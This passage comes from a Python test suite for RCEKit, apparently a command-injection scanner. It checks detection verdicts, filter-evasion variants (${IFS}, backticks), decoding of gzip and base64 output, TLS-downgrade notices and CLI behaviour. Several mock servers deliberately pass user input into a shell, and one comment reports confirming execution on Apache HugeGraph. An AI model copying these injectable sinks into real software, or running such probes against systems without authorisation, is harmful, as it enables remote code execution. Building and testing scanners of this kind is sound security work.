                # early. Measured: 10 sent here, 7 of them confirm.
                config={"evade": "low", "confirm_depth": "every"})
            confirmed = [r for r in results if r["verdict"] == "executed"]
            self.assertTrue(confirmed, "the ${IFS} variant must still execute and confirm")
            self.assertTrue(any("${IFS}" in r["payload"] for r in confirmed),
                            "no space-free payload executed against a shell sink")
        finally:
            server.shutdown()
            server.server_close()


class DetectionRobustnessTestCase(unittest.TestCase):
    """Supplementary regression tests distilled from validating RCEKit against a
    local VulnHub-class range: guarantees not otherwise locked in — encoding
    resilience, probe redundancy, and (most importantly) false-positive
    resistance, the tool's core promise."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def test_confirms_through_base64_encoded_output(self):
        # A sink whose command output is base64-encoded must still confirm:
        # _encoded_search peels the wrapper and finds the computed value.
        import base64
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo " + params.get("host", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, base64.b64encode(out.encode()).decode()

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/b64?host=FUZZ", methods=["reflected"])
            self.assertTrue([r for r in results if r["verdict"] == "executed"],
                            "base64-encoded command output must still confirm")

    def test_backtick_variant_survives_a_dollar_paren_filter(self):
        # A sink that strips "$(" defeats the $((..)) probe but not the backtick
        # `expr` variant — probe redundancy keeps the detection alive.
        import os

        def route(method, path, params, headers, body):
            ip = params.get("ip", "").replace("$(", "")
            pipe = sh_popen("ping -c 1 " + ip + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, "PING " + ip + "\n" + out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/filter?ip=FUZZ", methods=["reflected"])
            self.assertTrue([r for r in results if r["verdict"] == "executed"],
                            "the backtick variant must survive a $( filter")

    def test_eval_is_not_fooled_by_random_numbers_in_the_page(self):
        # A page full of large random numbers (session ids, timestamps) must not
        # trick EvalExpr: the product is boundary-fenced and differenced against
        # the payload-free control.
        import random as _random

        def route(method, path, params, headers, body):
            return 200, f"session={_random.randint(10**7, 10**8)} ts={_random.randint(10**7, 10**8)}"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [make_record(environment="python", context="raw")],
                url=f"{base}/x?q=FUZZ", methods=["eval"])
            self.assertFalse([r for r in results if r["verdict"] == "executed"],
                             "random numbers on the page must not be a false positive")

    def test_timing_is_not_fooled_by_random_latency(self):
        # A target with random per-request latency (but no injection) must not
        # confirm: the regression needs the response time to track the injected
        # delay linearly, which jitter cannot.
        import random as _random
        import time as _time

        def route(method, path, params, headers, body):
            _time.sleep(_random.uniform(0, 0.2))
            return 200, "ok"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["time"],
                config={"time_base": 0.6})
            self.assertFalse([r for r in results if r["verdict"] == "executed"],
                             "random latency must never be confirmed")
            self.assertTrue(all(r["verdict"] == "negative" for r in results),
                            "a non-linear latency response is negative, not even a candidate")


class ReflectionControlTestCase(unittest.TestCase):
    """The paired same-token control decides reflection from execution, so it
    must fire whenever the verdict's own encoded-aware search matched. Gating it
    on a plain regex let a target that wraps its output (base64/hex/url/html)
    skip the control entirely and be reported 'confirmed' on pure reflection —
    exactly the case _encoded_search exists for."""

    def setUp(self):
        self.gen = RCEKit()
        self.token = "AB12CD"
        self.record = make_record(
            payload="; echo " + self.token, mode="detection", category="detection",
            safety="safe", token=self.token, match=re.escape(self.token))

    def test_encoded_reflection_is_inconclusive_not_confirmed(self):
        import base64

        def route(method, path, params, headers, body):
            # Echoes the parameter back, base64-wrapped. Nothing is ever executed.
            return 200, base64.b64encode(("you sent " + params.get("q", "")).encode()).decode()

        with local_target(route) as base:
            results = self.gen.run_verification([self.record], url=f"{base}/echo?q=FUZZ")
        self.assertEqual(len(results), 1)
        self.assertEqual(results[0]["verdict"], "inconclusive", results[0])

    def test_genuine_execution_still_confirms_through_an_encoded_wrapper(self):
        import base64

        def route(method, path, params, headers, body):
            # Stands in for a real sink: only a command break-out yields output,
            # so the inert same-token control comes back empty-handed.
            query = params.get("q", "")
            echoed = query.split("echo ", 1)[1] if query.startswith("; echo ") else ""
            out = f"command output follows: {echoed}" if echoed else "nothing executed here"
            return 200, base64.b64encode(out.encode()).decode()

        with local_target(route) as base:
            results = self.gen.run_verification([self.record], url=f"{base}/sink?q=FUZZ")
        self.assertEqual(len(results), 1)
        self.assertEqual(results[0]["verdict"], "executed", results[0])


class CompressedResponseTestCase(unittest.TestCase):
    """A gzipped body carries the computed value without spelling it, so an
    oracle reading the raw bytes reports `negative` on a target that executed.

    Measured on Apache HugeGraph 1.2.0, which gzips its 200s and leaves its 4xx
    plain: the same run confirmed through a 400 carrying a Groovy exception and
    missed the 200 carrying real command execution. These hold the decode in
    place and hold the oracle to the same standard through it — a compressed
    response must not become a cheaper route to `executed`."""

    def setUp(self):
        self.gen = RCEKit()
        self.token = "AB12CD"
        self.record = make_record(
            payload="; echo " + self.token, mode="detection", category="detection",
            safety="safe", token=self.token, match=re.escape(self.token))

    @staticmethod
    def _gzip(text):
        import gzip
        return gzip.compress(text.encode())

    def test_gzip_body_is_decoded(self):
        self.assertEqual(decode_response_body(self._gzip("computed 1214788"), "gzip"),
                         "computed 1214788")

    def test_header_casing_and_whitespace_do_not_matter(self):
        self.assertEqual(decode_response_body(self._gzip("ok"), "  GZip "), "ok")

    def test_deflate_is_decoded_in_both_forms_that_ship_under_that_name(self):
        import zlib
        wrapped = zlib.compress(b"zlib-wrapped")
        raw = zlib.compressobj(wbits=-zlib.MAX_WBITS)
        bare = raw.compress(b"raw-deflate") + raw.flush()
        self.assertEqual(decode_response_body(wrapped, "deflate"), "zlib-wrapped")
        self.assertEqual(decode_response_body(bare, "deflate"), "raw-deflate")

    def test_stacked_encodings_are_undone_last_applied_first(self):
        import gzip
        doubled = gzip.compress(self._gzip("twice"))
        self.assertEqual(decode_response_body(doubled, "gzip, gzip"), "twice")

    def test_absent_or_identity_encoding_passes_the_body_through(self):
        for header in (None, "", "identity"):
            self.assertEqual(decode_response_body(b"plain body", header), "plain body")

    def test_an_encoding_the_stdlib_cannot_undo_returns_the_raw_body(self):
        # `br` and `zstd` need a third-party module and this tool has none to
        # add. The probe is lost either way; ending the run is the outcome
        # worth avoiding, since hundreds of probes may already have been spent.
        self.assertEqual(decode_response_body(b"\x1b\x07\x00brotli", "br"), "\x1b\x07\x00brotli")

    def test_a_body_that_lies_about_its_encoding_does_not_raise(self):
        self.assertEqual(decode_response_body(b"not actually gzip", "gzip"),
                         "not actually gzip")
        truncated = self._gzip("cut short")[:12]
        self.assertIsInstance(decode_response_body(truncated, "gzip"), str)

    def test_a_decompression_bomb_is_bounded(self):
        # A target chooses how much memory RCEKit allocates the moment it
        # compresses, and one-shot decompression handed it a blank cheque:
        # 203,860 bytes of gzip hold 200 MB of zeros. The ceiling has to hold
        # for both names, and the call has to come back rather than allocate.
        import gzip
        import zlib
        from rcekit import MAX_DECOMPRESSED_BODY
        payload = b"\x00" * (MAX_DECOMPRESSED_BODY * 4)
        for header, blob in (("gzip", gzip.compress(payload, 9)),
                             ("deflate", zlib.compress(payload, 9))):
            self.assertLess(len(blob), len(payload) // 100, header)
            body = decode_response_body(blob, header)
            self.assertEqual(len(body), MAX_DECOMPRESSED_BODY, header)

    def test_a_body_just_under_the_ceiling_is_decoded_whole(self):
        # The ceiling must bound a bomb without truncating an ordinary large
        # response, or it has traded a crash for a silent false negative.
        from rcekit import MAX_DECOMPRESSED_BODY
        text = "x" * (MAX_DECOMPRESSED_BODY - 64) + "computed 1214788"
        self.assertTrue(decode_response_body(self._gzip(text), "gzip")
                        .endswith("computed 1214788"))

    def test_a_multi_member_gzip_stream_is_followed(self):
        # `gzip.decompress` followed concatenated members, so the bounded
        # reader must too -- a ceiling that quietly became a truncation for a
        # server that concatenates would be the same false negative in a new
        # place.
        both = self._gzip("computed ") + self._gzip("1214788")
        self.assertEqual(decode_response_body(both, "gzip"), "computed 1214788")

    def test_execution_confirms_through_a_gzipped_response(self):
        # The regression. This sink executes -- only a command break-out yields
        # output -- and returns it gzipped, exactly as HugeGraph does. Before
        # the decode this came back `negative`: not "unreadable", but "the
        # probes reached the target and it is not vulnerable".
        def route(method, path, params, headers, body):
            query = params.get("q", "")
            echoed = query.split("echo ", 1)[1] if query.startswith("; echo ") else ""
            out = f"command output follows: {echoed}" if echoed else "nothing executed here"
            return 200, self._gzip(out), [("Content-Encoding", "gzip")]

        with local_target(route) as base:
            results = self.gen.run_verification([self.record], url=f"{base}/sink?q=FUZZ")
        self.assertEqual(len(results), 1)
        self.assertEqual(results[0]["verdict"], "executed", results[0])

    def test_reflection_through_a_gzipped_response_still_does_not_confirm(self):
        # The fix widens what the oracle can read, not what counts as proof. A
        # target that only echoes must stay unconfirmed through the decode, or
        # decompression has become a route to `executed` that execution is not.
        def route(method, path, params, headers, body):
            return 200, self._gzip("you sent " + params.get("q", "")), \
                [("Content-Encoding", "gzip")]

        with local_target(route) as base:
            results = self.gen.run_verification([self.record], url=f"{base}/echo?q=FUZZ")
        self.assertEqual(len(results), 1)
        self.assertNotEqual(results[0]["verdict"], "executed", results[0])

    def test_an_error_body_is_decoded_too(self):
        # The evaluator that surfaces its value only in a 500 or a 400 is the
        # case the non-2xx read exists for, and it reaches the oracle through a
        # different branch -- the HTTPError one -- which the success path's
        # decode does not cover.
        def route(method, path, params, headers, body):
            query = params.get("q", "")
            echoed = query.split("echo ", 1)[1] if query.startswith("; echo ") else ""
            out = f"stack trace: {echoed}" if echoed else "nothing executed here"
            return 500, self._gzip(out), [("Content-Encoding", "gzip")]

        with local_target(route) as base:
            results = self.gen.run_verification([self.record], url=f"{base}/sink?q=FUZZ")
        self.assertEqual(len(results), 1)
        self.assertEqual(results[0]["verdict"], "executed", results[0])


class InsecureDowngradeNoticeTestCase(unittest.TestCase):
    """`--insecure` now gives up more than certificate identity, so the run says
    so. An operator on a monitored engagement should read the full extent in the
    transcript rather than infer it from a help string."""

    def _run(self, *extra):
        return subprocess.run(
            [sys.executable, str(SCRIPT), "--acknowledge-consent", "--categories", "basic_enum",
             "--environments", "unix", "--max-payloads", "1",
             "--verify-url", "https://127.0.0.1:1/?q=FUZZ", *extra],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)

    def test_the_downgrade_is_stated_when_it_is_taken(self):
        result = self._run("--insecure")
        self.assertIn("--insecure", result.stdout)
        self.assertIn("downgraded", result.stdout)
        self.assertIn("no authenticity guarantee", result.stdout)

    def test_a_run_without_the_flag_says_nothing_about_a_downgrade(self):
        # The notice must describe this run, not TLS in general.
        result = self._run()
        self.assertNotIn("downgraded", result.stdout)

    def test_a_plain_http_target_is_not_told_its_tls_was_downgraded(self):
        # urllib ignores an SSL context on http://, so nothing was downgraded.
        # Announcing it anyway is the same defect as reporting a probe that was
        # never sent, in the one line written to be an audit of the run.
        result = subprocess.run(
            [sys.executable, str(SCRIPT), "--acknowledge-consent", "--categories", "basic_enum",
             "--environments", "unix", "--max-payloads", "1", "--insecure",
             "--verify-url", "http://127.0.0.1:1/?q=FUZZ"],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)
        self.assertNotIn("downgraded", result.stdout)

    def test_a_run_that_opens_no_connection_says_nothing_either(self):
        # Generation only: --insecure is accepted, no TLS context is ever built.
        with tempfile.TemporaryDirectory() as tmp:
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent", "--categories",
                 "basic_enum", "--environments", "unix", "--max-payloads", "1", "--insecure",
                 "-o", str(Path(tmp) / "out.txt")],
                cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)
        self.assertNotIn("downgraded", result.stdout)

    def test_the_notice_names_only_the_rungs_that_took(self):
        # A build may refuse either rung; the line must report what was applied,
        # not what was asked for.
        import contextlib
        import io
        import ssl

        generator = RCEKit()
        generator.insecure = True
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            ctx = generator._verify_ssl_context()
            generator._announce_insecure("https://target.example/")
        printed = buffer.getvalue()
        self.assertIn("no certificate or hostname check", printed)
        self.assertEqual("OpenSSL security level 0" in printed,
                         {c["name"] for c in ctx.get_ciphers()}
                         != {c["name"] for c in ssl.create_default_context().get_ciphers()})
        self.assertEqual("TLS 1.0 allowed" in printed,
                         ctx.minimum_version == ssl.TLSVersion.TLSv1)

    def test_the_context_survives_a_redirect_into_tls(self):
        """An `http://` target may land on a self-signed `https://` one.

        urllib follows a redirect with the handler it was given, so gating the
        context on the *original* scheme made `--insecure` stop working on
        exactly the flow an operator reaches for it on: the redirected request
        went out through the default verifying handler and failed, with the flag
        set. The context is built whatever the scheme; only the notice waits to
        learn whether TLS was really used."""
        generator = RCEKit()
        generator.insecure = True
        self.assertIsNotNone(generator._verify_ssl_context(),
                             "the permissive context must exist for a possible redirect")
        generator_without = RCEKit()
        self.assertIsNone(generator_without._verify_ssl_context(),
                          "a run that did not ask still verifies certificates")

    def test_a_redirect_into_tls_is_announced_after_the_fact(self):
        # The notice follows the connection, not the argument: nothing is said
        # for the http:// target, and it is said once the response reveals TLS.
        import contextlib
        import io

        generator = RCEKit()
        generator.insecure = True
        generator._verify_ssl_context()
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            generator._announce_insecure("http://target.example/")
            self.assertEqual(buffer.getvalue(), "", "plain HTTP announces nothing")
            generator._announce_insecure("https://target.example/after")
        self.assertIn("--insecure:", buffer.getvalue())

    def test_the_notice_is_printed_once_per_run(self):
        import contextlib
        import io
        generator = RCEKit()
        generator.insecure = True
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            for _ in range(5):
                generator._verify_ssl_context()
                generator._announce_insecure("https://target.example/")
        self.assertEqual(buffer.getvalue().count("--insecure:"), 1)


class CLIExitCodeTestCase(unittest.TestCase):
    """Every refusal to run must exit non-zero so CI and wrapper scripts can
    branch on the status instead of scraping stdout. A completed run exits 0
    even when it confirmed nothing — that is a result, not a failure."""

    def _run(self, *args):
        return subprocess.run(
            [sys.executable, str(SCRIPT), *args],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120,
        )

    def test_missing_consent_exits_non_zero(self):
        result = self._run("--categories", "basic_enum", "--environments", "unix")
        self.assertEqual(result.returncode, 1)
        self.assertIn("consent", result.stdout.lower())

    def test_unloadable_target_profile_exits_non_zero(self):
        result = self._run("--acknowledge-consent", "--target-profile", "/no/such/profile.json")
        self.assertEqual(result.returncode, 1)

    def test_verify_without_fuzz_marker_exits_non_zero(self):
        result = self._run("--acknowledge-consent", "--verify-url", "http://127.0.0.1:1/nomarker")
        self.assertEqual(result.returncode, 1)
        self.assertIn("FUZZ", result.stdout)

    def test_unknown_detection_method_exits_non_zero(self):
        result = self._run("--acknowledge-consent", "--categories", "basic_enum",
                           "--environments", "unix", "--max-payloads", "1",
                           "--methods", "nosuchmethod",
                           "--verify-url", "http://127.0.0.1:1/?q=FUZZ")
        self.assertEqual(result.returncode, 1)
        self.assertIn("Unknown --methods", result.stdout)

    def test_file_method_without_webroot_exits_non_zero(self):
        result = self._run("--acknowledge-consent", "--categories", "basic_enum",
                           "--environments", "unix", "--max-payloads", "1",
                           "--methods", "file",
                           "--verify-url", "http://127.0.0.1:1/?q=FUZZ")
        self.assertEqual(result.returncode, 1)
        self.assertIn("--webroot", result.stdout)

    def test_unreadable_request_file_exits_non_zero(self):
        result = self._run("--acknowledge-consent", "-r", "/no/such/request.txt")
        self.assertEqual(result.returncode, 1)

    def test_request_file_without_injection_point_exits_non_zero(self):
        with tempfile.TemporaryDirectory() as tmp:
            req = Path(tmp) / "req.txt"
            req.write_text("GET /a=1 HTTP/1.1\nHost: target.example\n\n")
            result = self._run("--acknowledge-consent", "-r", str(req))
            self.assertEqual(result.returncode, 1)

    def test_completed_generation_exits_zero(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "d.txt"
            result = self._run("--detection-only", "--environments", "unix", "-o", str(out))
            self.assertEqual(result.returncode, 0)


class BannerAndStreamsTestCase(unittest.TestCase):
    """What the run says about itself, and on which stream it says it.

    stdout is the report, and it has been read out of pipes and redirects
    since before any of this existed. So everything added here goes to stderr,
    and the test that matters is not that the banner appears -- it is that
    stdout did not move: byte for byte, with the banner and without it.

    Every run below uses a temporary cwd, because `configure_logging` opens
    `rcekit.log` wherever the process starts and a test suite should not
    litter the checkout. The corpus is found relative to the module rather
    than to cwd, so this changes nothing about what the runs do."""

    def _run(self, *args):
        with tempfile.TemporaryDirectory() as tmp:
            return subprocess.run(
                [sys.executable, str(SCRIPT), *args],
                cwd=tmp, capture_output=True, text=True, timeout=180)

    def test_the_banner_goes_to_stderr(self):
        result = self._run("--doctor")
        self.assertIn("RCEKit " + rcekit.__version__, result.stderr)
        self.assertIn("executed means the target executed the input",
                      result.stderr)
        self.assertNotIn("RCEKit " + rcekit.__version__, result.stdout)

    def test_stdout_is_identical_with_and_without_the_banner(self):
        """The whole guarantee, in one assertion.

        Anything that was reading these runs keeps reading exactly what it
        read before -- which is why the banner could be added at all without
        it being a change to a published surface."""
        loud = self._run("--doctor")
        quiet = self._run("--quiet", "--doctor")
        self.assertEqual(loud.stdout, quiet.stdout)
        self.assertEqual(loud.returncode, quiet.returncode)
        self.assertTrue(loud.stderr.strip(), "the banner should be on stderr")
        self.assertEqual(quiet.stderr, "", "--quiet should leave stderr empty")

    def test_the_banner_is_two_lines(self):
        """Two, deliberately. The screen belongs to the findings, and a
        figlet an operator scrolls past in a demo costs more than it gives."""
        result = self._run("--doctor")
        lines = [line for line in result.stderr.splitlines() if line.strip()]
        self.assertEqual(len(lines), 2, lines)

    def test_the_second_line_states_the_tier_rule_the_readme_states(self):
        """One rule, one wording. A banner that paraphrases it is a third copy
        to keep in sync, and this is the claim the project rests on."""
        result = self._run("--doctor")
        banner = " ".join(result.stderr.split())
        readme_text = (REPO_ROOT / "README.md").read_text(encoding="utf-8")
        # The claim, not the markup. The README sets the two verdict names in
        # backticks and the sentence in bold, which is presentation; a banner
        # cannot carry either, and comparing them would be comparing Markdown.
        readme = " ".join(readme_text.replace("`", "").replace("*", "").split())
        for claim in ("executed means the target executed the input",
                      "negative means the probes reached it"):
            with self.subTest(claim=claim):
                self.assertIn(claim, banner)
                self.assertIn(claim, readme)

    def test_version_and_help_print_no_banner(self):
        for flag in ("--version", "--help"):
            with self.subTest(flag=flag):
                result = self._run(flag)
                self.assertEqual(result.returncode, 0)
                self.assertNotIn("RCEKit " + rcekit.__version__, result.stderr)

    def test_a_log_record_does_not_land_on_stdout(self):
        """A log record is not part of the report. On stdout it was printing
        the same fact the report prints, with a timestamp in front of it."""
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "d.txt"
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--detection-only",
                 "--environments", "unix", "--max-payloads", "2",
                 "-o", str(out)],
                cwd=tmp, capture_output=True, text=True, timeout=180)
        self.assertEqual(result.returncode, 0, result.stderr[-400:])
        self.assertIn("Generated", result.stdout, "the report line stays")
        self.assertNotIn("INFO", result.stdout)
        self.assertIn("Successfully generated", result.stderr,
                      "the log record moved rather than disappearing")

    def test_the_configuration_echo_is_tagged_config_not_detect(self):
        """A heading was the first attempt and it was not enough.

        The lines under it still wore the tag the findings wear, so on a real
        terminal the run's own settings still scanned as results. The tag is
        what a reader's eye follows, so the tag is what had to change.

        Port 1, so nothing is sent anywhere: the configuration echo is printed
        before the first probe, which is the point of it."""
        result = self._run(
            "--acknowledge-consent", "--verify-url",
            "http://127.0.0.1:1/x?cmd=FUZZ", "--methods", "reflected",
            "--max-payloads", "1", "--environments", "unix",
            "--contexts", "raw")
        for line in ("[config] sink shell:", "[config] sink shapes:",
                     "[config] methods:"):
            with self.subTest(line=line):
                self.assertIn(line, result.stdout)
        # Including the shape descriptions, which are that block's own detail
        # and came from a helper that baked the old tag in.
        self.assertIn("[config]   raw ", result.stdout)
        for line in result.stdout.splitlines():
            if not line.startswith("[detect]"):
                continue
            for setting in ("sink shell:", "sink shapes:", "methods:"):
                with self.subTest(leaked=setting):
                    self.assertNotIn(
                        setting, line,
                        f"a configuration line is still tagged [detect]: {line}")

    def test_the_run_states_its_own_verdict_last(self):
        """`overall_detection_verdict` was computed for --detect-json, for the
        per-point marker and for one advice condition, and never said out
        loud. A run ended on a paragraph of suggestions and an operator on a
        real terminal could not find what it had decided."""
        result = self._run(
            "--acknowledge-consent", "--verify-url",
            "http://127.0.0.1:1/x?cmd=FUZZ", "--methods", "reflected",
            "--max-payloads", "1", "--environments", "unix",
            "--contexts", "raw")
        lines = [line for line in result.stdout.splitlines() if line.strip()]
        self.assertTrue(lines, "the run printed nothing")
        self.assertRegex(
            lines[-1], r"^\[detect\] VERDICT: [a-z-]+ -- .",
            "the last line of a run should be the run's verdict")
        self.assertIn("error", lines[-1],
                      "nothing reached port 1, so the verdict is `error`")

    def test_stdout_is_line_buffered_so_a_piped_run_is_visible(self):
        """Block-buffered and never flushed, a redirected run printed nothing
        at all until it exited: measured at 50.2s to the first line against a
        target that accepts and does not answer, where the same run now prints
        it in 0.2s. An operator watching that cannot tell it from a hang."""
        probe = ("import sys, rcekit; rcekit.unbuffer_console(); "
                 "print(sys.stdout.line_buffering)")
        with tempfile.TemporaryDirectory() as tmp:
            result = subprocess.run(
                [sys.executable, "-c", probe],
                cwd=tmp, capture_output=True, text=True, timeout=120,
                env=dict(os.environ, PYTHONPATH=str(REPO_ROOT)))
        self.assertEqual(result.returncode, 0, result.stderr[-400:])
        self.assertEqual(result.stdout.strip().splitlines()[-1], "True")

    def test_unbuffering_a_replaced_stream_does_not_raise(self):
        """A host application may have put something without `reconfigure`
        there, exactly as `soften_console_encoding` already allows for."""
        import io as _io
        stdout, stderr = sys.stdout, sys.stderr
        try:
            sys.stdout = sys.stderr = _io.StringIO()
            rcekit.unbuffer_console()
        finally:
            sys.stdout, sys.stderr = stdout, stderr


class ColourTestCase(unittest.TestCase):
    """Hue encodes the tier, and the tier rule decides the palette.

    The interesting assertion in here is the one about green. `negative` means
    the probes reached the target; it does not mean the target is safe. Green
    says the second thing, so there is no green in the palette and no entry for
    `negative` at all -- a reader who sees no colour on a row has been told
    exactly what the verdict says and nothing more."""

    @staticmethod
    def _env(**values):
        """Set/clear the three variables colour detection reads, restorably."""
        saved = {k: os.environ.get(k) for k in
                 ("NO_COLOR", "TERM", "FORCE_COLOR")}
        for key in saved:
            os.environ.pop(key, None)
        for key, value in values.items():
            if value is not None:
                os.environ[key] = value
        return saved

    @staticmethod
    def _restore(saved):
        for key, value in saved.items():
            os.environ.pop(key, None)
            if value is not None:
                os.environ[key] = value

    class _TTY:
        def isatty(self):
            return True

    class _Pipe:
        def isatty(self):
            return False

    def test_no_green_anywhere_in_the_palette(self):
        """Green would read as 'nothing here'. `negative` does not mean that,
        and `blocked`, `error` and `nothing-tested` mean almost the opposite."""
        for tier, code in rcekit.TIER_SGR.items():
            with self.subTest(tier=tier):
                parameters = code.lstrip("\x1b[").rstrip("m").split(";")
                self.assertNotIn("32", parameters,
                                 f"{tier} is green, which reads as safe")
                self.assertNotIn("92", parameters)

    def test_negative_is_coloured_but_never_green(self):
        """Leaving `negative` plain was the first answer and it was wrong in
        practice: a clean run is the commonest outcome, and with nothing
        painted its summary was indistinguishable from the configuration echo
        above it -- the whole report rendered grey and the operator had to
        hunt for the result.

        The rule that actually matters is narrower than "no colour", and it
        survives: nothing is green. Green reads as "nothing here", and
        `negative` means the probes reached the target."""
        self.assertIn("negative", rcekit.TIER_SGR)
        code = rcekit.TIER_SGR["negative"]
        parameters = code.lstrip("\x1b[").rstrip("m").split(";")
        self.assertNotIn("32", parameters)
        self.assertNotIn("92", parameters)
        # And not the colour reserved for the one tier that is execution.
        self.assertNotEqual(code, rcekit.TIER_SGR["executed"])

    def test_every_tier_the_engine_reports_is_either_painted_or_plain(self):
        """The palette may not invent a verdict the engine never emits: a
        colour for a name nothing reports is a tier somebody will go looking
        for."""
        known = set(rcekit.VERDICT_PRIORITY) | {
            "negative", "inconclusive", "blocked", "error", "nothing-tested"}
        self.assertEqual(sorted(set(rcekit.TIER_SGR) - known), [])

    def test_a_painted_span_always_resets(self):
        """A truncated line must not leak its attributes into the next one."""
        rcekit.enable_colour(True)
        try:
            for tier in rcekit.TIER_SGR:
                with self.subTest(tier=tier):
                    painted = rcekit.paint("x", tier)
                    self.assertTrue(painted.endswith(rcekit.SGR_RESET))
            self.assertTrue(rcekit.bold("x").endswith(rcekit.SGR_RESET))
        finally:
            rcekit.enable_colour(False)

    def test_paint_is_a_no_op_when_colour_is_off(self):
        rcekit.enable_colour(False)
        self.assertEqual(rcekit.paint("EXECUTED (1):", rcekit.EXECUTION_TIER),
                         "EXECUTED (1):")
        self.assertEqual(rcekit.bold("[!] x"), "[!] x")

    def test_the_decision_matrix(self):
        cases = (
            ("a terminal, clean environment", self._TTY(), "auto", {}, True),
            ("a pipe", self._Pipe(), "auto", {}, False),
            ("NO_COLOR set", self._TTY(), "auto", {"NO_COLOR": "1"}, False),
            # The convention is presence, not truthiness -- but an empty value
            # is absence for an environment variable, so this stays coloured.
            ("NO_COLOR empty", self._TTY(), "auto", {"NO_COLOR": ""}, True),
            ("TERM=dumb", self._TTY(), "auto", {"TERM": "dumb"}, False),
            ("FORCE_COLOR on a pipe", self._Pipe(), "auto",
             {"FORCE_COLOR": "1"}, True),
            ("--color never", self._TTY(), "never", {}, False),
            ("--color always on a pipe", self._Pipe(), "always", {}, True),
            ("never beats NO_COLOR", self._TTY(), "never", {"NO_COLOR": "1"},
             False),
            ("always beats NO_COLOR", self._TTY(), "always", {"NO_COLOR": "1"},
             True),
        )
        for label, stream, choice, env, expected in cases:
            with self.subTest(case=label):
                saved = self._env(**env)
                try:
                    self.assertEqual(rcekit.want_colour(stream, choice),
                                     expected)
                finally:
                    self._restore(saved)

    def test_a_stream_without_isatty_gets_no_colour(self):
        saved = self._env()
        try:
            self.assertFalse(rcekit.want_colour(object(), "auto"))
        finally:
            self._restore(saved)

    def test_every_verdict_has_a_sentence_on_the_verdict_line(self):
        """A verdict added later must not reach that line as a bare name with
        no idea what it asserts."""
        known = set(rcekit.VERDICT_PRIORITY) | {
            "negative", "inconclusive", "blocked", "error", "nothing-tested"}
        missing = sorted(known - set(rcekit.VERDICT_MEANING))
        self.assertEqual(missing, [],
                         f"verdicts with no sentence on the verdict line: {missing}")
        self.assertEqual(sorted(set(rcekit.VERDICT_MEANING) - known), [],
                         "the table glosses a verdict the engine never emits")

    def test_an_operator_notice_is_bold(self):
        """3.14.0 shipped `bold`, documented `[!]` as bold in its changelog,
        and never called it from anywhere: the function was tested and its use
        was not, so the claim and the code disagreed for a release. This test
        is on the use."""
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "p.txt"
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--color", "always",
                 "-o", str(out)],
                cwd=tmp, capture_output=True, text=True, timeout=180)
        notice = [line for line in result.stdout.splitlines()
                  if "[!]" in line]
        self.assertTrue(notice, "expected the consent notice on stdout")
        for line in notice:
            with self.subTest(line=line[:40]):
                self.assertTrue(line.startswith(rcekit.SGR_BOLD), line[:60])
                self.assertTrue(line.endswith(rcekit.SGR_RESET), line[-20:])

    def test_enabling_ansi_is_a_no_op_away_from_windows(self):
        """A POSIX terminal reads ANSI without being asked, and the CI matrix
        that proves this project works is Linux."""
        saved = sys.platform
        try:
            sys.platform = "linux"
            self.assertTrue(rcekit.enable_ansi())
            sys.platform = "darwin"
            self.assertTrue(rcekit.enable_ansi())
        finally:
            sys.platform = saved

    def test_enabling_ansi_answers_rather_than_raising(self):
        """Whatever the host is, this has to return a usable answer: a
        traceback out of a colour decision would end a run that had findings
        to print."""
        result = rcekit.enable_ansi()
        self.assertIsInstance(result, bool)

    def test_a_redirected_stdout_is_never_told_it_can_render_ansi(self):
        """On Windows `GetConsoleMode` fails on a pipe, which is the same
        answer as "do not colour this". Checked in a subprocess so the test
        runner's own stdout is not what is being measured, and skipped off
        Windows where the question does not arise."""
        if not sys.platform.startswith("win"):
            self.skipTest("Windows-only console behaviour")
        probe = "import rcekit, sys; print(rcekit.enable_ansi())"
        with tempfile.TemporaryDirectory() as tmp:
            result = subprocess.run(
                [sys.executable, "-c", probe],
                cwd=tmp, capture_output=True, text=True, timeout=120,
                env=dict(os.environ, PYTHONPATH=str(REPO_ROOT)))
        self.assertEqual(result.returncode, 0, result.stderr[-300:])
        self.assertEqual(result.stdout.strip(), "False")

    def test_a_redirected_report_carries_no_escape_sequence(self):
        """The guarantee for everything that reads these runs out of a pipe,
        and the reason the two escaping tests above still hold."""
        with tempfile.TemporaryDirectory() as tmp:
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--verify-url", "http://127.0.0.1:1/x?cmd=FUZZ",
                 "--methods", "reflected", "--max-payloads", "1",
                 "--environments", "unix", "--contexts", "raw"],
                cwd=tmp, capture_output=True, text=True, timeout=180)
        self.assertEqual(result.returncode, 0, result.stderr[-400:])
        self.assertIn("[detect] sent", result.stdout)
        self.assertNotIn("\x1b", result.stdout)
        self.assertNotIn("\x1b", result.stderr)

    def test_color_always_paints_the_verdict_and_nothing_else(self):
        with tempfile.TemporaryDirectory() as tmp:
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--color", "always",
                 "--acknowledge-consent",
                 "--verify-url", "http://127.0.0.1:1/x?cmd=FUZZ",
                 "--methods", "reflected", "--max-payloads", "1",
                 "--environments", "unix", "--contexts", "raw"],
                cwd=tmp, capture_output=True, text=True, timeout=180)
        self.assertEqual(result.returncode, 0, result.stderr[-400:])
